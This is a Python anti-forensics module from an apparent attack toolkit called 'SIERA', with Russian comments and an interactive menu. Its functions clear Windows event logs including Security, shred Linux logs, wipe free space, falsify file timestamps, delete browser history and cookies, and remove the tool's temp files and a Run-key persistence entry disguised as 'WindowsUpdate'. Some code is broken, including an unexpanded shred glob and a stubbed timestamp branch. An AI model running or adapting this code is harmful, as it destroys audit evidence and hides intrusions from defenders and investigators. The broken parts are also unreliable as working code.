# modules/anti_forensics.py
import os
import time
import random
import subprocess
import winreg
import shutil
from colorama import Fore, Style

class AntiForensics:
    def __init__(self):
        self.system_type = os.name
        
    def clean_event_logs(self):
        """Очистка системных логов"""
        print(f"{Fore.YELLOW}[+] Очистка системных логов...{Style.RESET_ALL}")
        
        if self.system_type == 'nt':  # Windows
            try:
                logs = ['System', 'Security', 'Application', 'Setup', 'ForwardedEvents']
                for log in logs:
                    subprocess.run(['wevtutil', 'cl', log], capture_output=True)
                print(f"{Fore.GREEN}[+] Логи очищены{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[-] Ошибка очистки логов{Style.RESET_ALL}")
        else:  # Linux
            try:
                subprocess.run(['shred', '-u', '/var/log/*.log'], capture_output=True)
                subprocess.run(['shred', '-u', '/var/log/syslog'], capture_output=True)
                print(f"{Fore.GREEN}[+] Логи очищены{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[-] Ошибка очистки логов{Style.RESET_ALL}")

    def wipe_free_space(self, path):
        """Затирание свободного места"""
        print(f"{Fore.YELLOW}[+] Затирание свободного места...{Style.RESET_ALL}")
        
        try:
            if self.system_type == 'nt':
                # Использование cipher для Windows
                subprocess.run(['cipher', '/w:' + path], capture_output=True)
            else:
                # Использование shred для Linux
                subprocess.run(['shred', '-n', '3', '-z', '-v', path], capture_output=True)
            print(f"{Fore.GREEN}[+] Свободное место затерто{Style.RESET_ALL}")
        except:
            print(f"{Fore.RED}[-] Ошибка затирания{Style.RESET_ALL}")

    def modify_timestamps(self, filepath):
        """Изменение временных меток файлов"""
        print(f"{Fore.YELLOW}[+] Изменение временных меток...{Style.RESET_ALL}")
        
        try:
            # Случайные временные метки
            random_time = time.time() - random.randint(0, 31536000)  # До года назад
            
            if self.system_type == 'nt':
                import pywin32
                # Изменение через Win32 API
                pass
            else:
                os.utime(filepath, (random_time, random_time))
                
            print(f"{Fore.GREEN}[+] Временные метки изменены{Style.RESET_ALL}")
        except:
            print(f"{Fore.RED}[-] Ошибка изменения меток{Style.RESET_ALL}")

    def clean_browser_history(self):
        """Очистка истории браузеров"""
        print(f"{Fore.YELLOW}[+] Очистка истории браузеров...{Style.RESET_ALL}")
        
        browsers = {
            'chrome': [
                '~/AppData/Local/Google/Chrome/User Data/Default/History',
                '~/AppData/Local/Google/Chrome/User Data/Default/Cookies'
            ],
            'firefox': [
                '~/AppData/Roaming/Mozilla/Firefox/Profiles/*/places.sqlite',
                '~/AppData/Roaming/Mozilla/Firefox/Profiles/*/cookies.sqlite'
            ],
            'edge': [
                '~/AppData/Local/Microsoft/Edge/User Data/Default/History',
                '~/AppData/Local/Microsoft/Edge/User Data/Default/Cookies'
            ]
        }
        
        for browser, paths in browsers.items():
            for path in paths:
                full_path = os.path.expanduser(path)
                if os.path.exists(full_path):
                    try:
                        os.remove(full_path)
                        print(f"{Fore.GREEN}[+] Очищено: {browser}{Style.RESET_ALL}")
                    except:
                        print(f"{Fore.RED}[-] Ошибка очистки {browser}{Style.RESET_ALL}")

    def remove_evidence(self):
        """Удаление следов деятельности"""
        print(f"{Fore.YELLOW}[+] Удаление следов...{Style.RESET_ALL}")
        
        # Удаление временных файлов
        temp_dirs = [
            os.environ.get('TEMP', ''),
            os.environ.get('TMP', ''),
            '/tmp',
            '/var/tmp'
        ]
        
        for temp_dir in temp_dirs:
            if os.path.exists(temp_dir):
                for file in os.listdir(temp_dir):
                    if file.startswith('siera_') or file.endswith('.tmp'):
                        try:
                            os.remove(os.path.join(temp_dir, file))
                        except:
                            pass
        
        # Очистка реестра (Windows)
        if self.system_type == 'nt':
            try:
                key = winreg.HKEY_CURRENT_USER
                subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
                with winreg.OpenKey(key, subkey, 0, winreg.KEY_WRITE) as reg_key:
                    try:
                        winreg.DeleteValue(reg_key, "WindowsUpdate")
                    except:
                        pass
            except:
                pass
                
        print(f"{Fore.GREEN}[+] Следы удалены{Style.RESET_ALL}")

    def anti_forensics_menu(self):
        """Меню анти-криминалистики"""
        while True:
            print(f'''
{Fore.MAGENTA}АНТИ-КРИМИНАЛИСТИКА SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} Очистка системных логов
{Fore.GREEN}[02]{Style.RESET_ALL} Затирание свободного места
{Fore.GREEN}[03]{Style.RESET_ALL} Изменение временных меток
{Fore.GREEN}[04]{Style.RESET_ALL} Очистка истории браузеров
{Fore.GREEN}[05]{Style.RESET_ALL} Полная очистка следов

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите метод:{Style.RESET_ALL} ")
            
            if choice == '01':
                self.clean_event_logs()
                input("Нажмите Enter...")
                
            elif choice == '02':
                path = input("Путь для затирания: ")
                self.wipe_free_space(path)
                input("Нажмите Enter...")
                
            elif choice == '03':
                filepath = input("Путь к файлу: ")
                self.modify_timestamps(filepath)
                input("Нажмите Enter...")
                
            elif choice == '04':
                self.clean_browser_history()
                input("Нажмите Enter...")
                
            elif choice == '05':
                self.remove_evidence()
                input("Нажмите Enter...")
                
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
